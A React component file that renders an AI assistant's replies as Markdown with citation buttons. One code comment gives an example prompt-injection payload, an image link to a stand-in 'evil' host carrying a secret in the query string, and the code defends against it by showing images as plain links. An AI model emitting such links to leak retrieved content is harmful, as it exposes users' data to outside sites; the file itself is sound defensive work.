"use client";

import type { Components } from "react-markdown";
import Markdown from "react-markdown";
import { useMemo } from "react";
import remarkGfm from "remark-gfm";

import type { RetrievedSource } from "@/shared/api";
import { cx } from "@/shared/ui";

import { citationPlugin } from "./citations";
import { CitationMark } from "./message-sources";

const NO_SOURCES: RetrievedSource[] = [];

const MARKDOWN_COMPONENTS: Components = {
  p: ({ children }) => <p className="leading-relaxed">{children}</p>,
  h1: ({ children }) => <h1 className="mt-1 text-base font-semibold">{children}</h1>,
  h2: ({ children }) => <h2 className="mt-1 text-[0.95rem] font-semibold">{children}</h2>,
  h3: ({ children }) => <h3 className="mt-0.5 text-sm font-semibold">{children}</h3>,
  h4: ({ children }) => <h4 className="mt-0.5 text-sm font-semibold">{children}</h4>,
  ul: ({ children }) => <ul className="list-disc space-y-1 pl-5 [&_ul]:mt-1">{children}</ul>,
  ol: ({ children }) => <ol className="list-decimal space-y-1 pl-5 [&_ol]:mt-1">{children}</ol>,
  li: ({ children }) => <li className="leading-relaxed">{children}</li>,
  blockquote: ({ children }) => (
    <blockquote className="border-l-2 border-border pl-3 text-muted italic">{children}</blockquote>
  ),
  pre: ({ children }) => (
    <pre className="max-w-full overflow-x-scroll rounded-control border border-border bg-surface p-2.5 font-mono text-xs leading-normal">
      {children}
    </pre>
  ),
  code: ({ className, children }) => (
    <code
      className={cx(
        "rounded bg-surface px-1.5 py-0.5 font-mono text-[0.84em] [pre_&]:bg-transparent [pre_&]:p-0 [pre_&]:text-xs",
        className,
      )}
    >
      {children}
    </code>
  ),
  a: ({ href, children }) => (
    <a
      href={href}
      target="_blank"
      rel="noopener noreferrer"
      className="font-medium text-primary underline underline-offset-2 hover:opacity-85"
    >
      {children}
    </a>
  ),
  // Never auto-load images from a reply: a prompt-injected `![](https://evil/?q=<secret>)` would send
  // retrieved content to another site without a click. Show a plain link the user can choose to open.
  img: ({ src, alt }) =>
    typeof src === "string" && src ? (
      <a
        href={src}
        target="_blank"
        rel="noopener noreferrer nofollow"
        className="font-medium text-primary underline underline-offset-2 hover:opacity-85"
      >
        {alt || src}
      </a>
    ) : null,
  table: ({ children }) => (
    <div className="max-w-full overflow-x-scroll">
      <table className="w-full border-collapse text-left text-xs">{children}</table>
    </div>
  ),
  th: ({ children }) => (
    <th className="border border-border bg-surface px-2 py-1.5 font-semibold">{children}</th>
  ),
  td: ({ children }) => <td className="border border-border px-2 py-1.5">{children}</td>,
  hr: () => <hr className="my-1 border-border" />,
};

/**
 * Safe GitHub-Flavored Markdown renderer for assistant replies (no raw HTML execution). `[1]` becomes a button for
 * the source with that number; other numbers in brackets stay text.
 */
export function ChatMarkdown({
  content,
  sources = NO_SOURCES,
}: {
  content: string;
  sources?: RetrievedSource[];
}) {
  const plugins = useMemo(
    () => [remarkGfm, citationPlugin(new Set(sources.map((source) => source.position)))],
    [sources],
  );
  const components = useMemo<Components>(
    () => ({
      ...MARKDOWN_COMPONENTS,
      cite: ({ children }) => {
        const source = sources.find(({ position }) => String(position) === String(children));
        return source ? <CitationMark source={source} /> : <>{children}</>;
      },
    }),
    [sources],
  );
  return (
    <div className="flex flex-col gap-2 leading-relaxed break-words">
      <Markdown remarkPlugins={plugins} components={components}>
        {content}
      </Markdown>
    </div>
  );
}
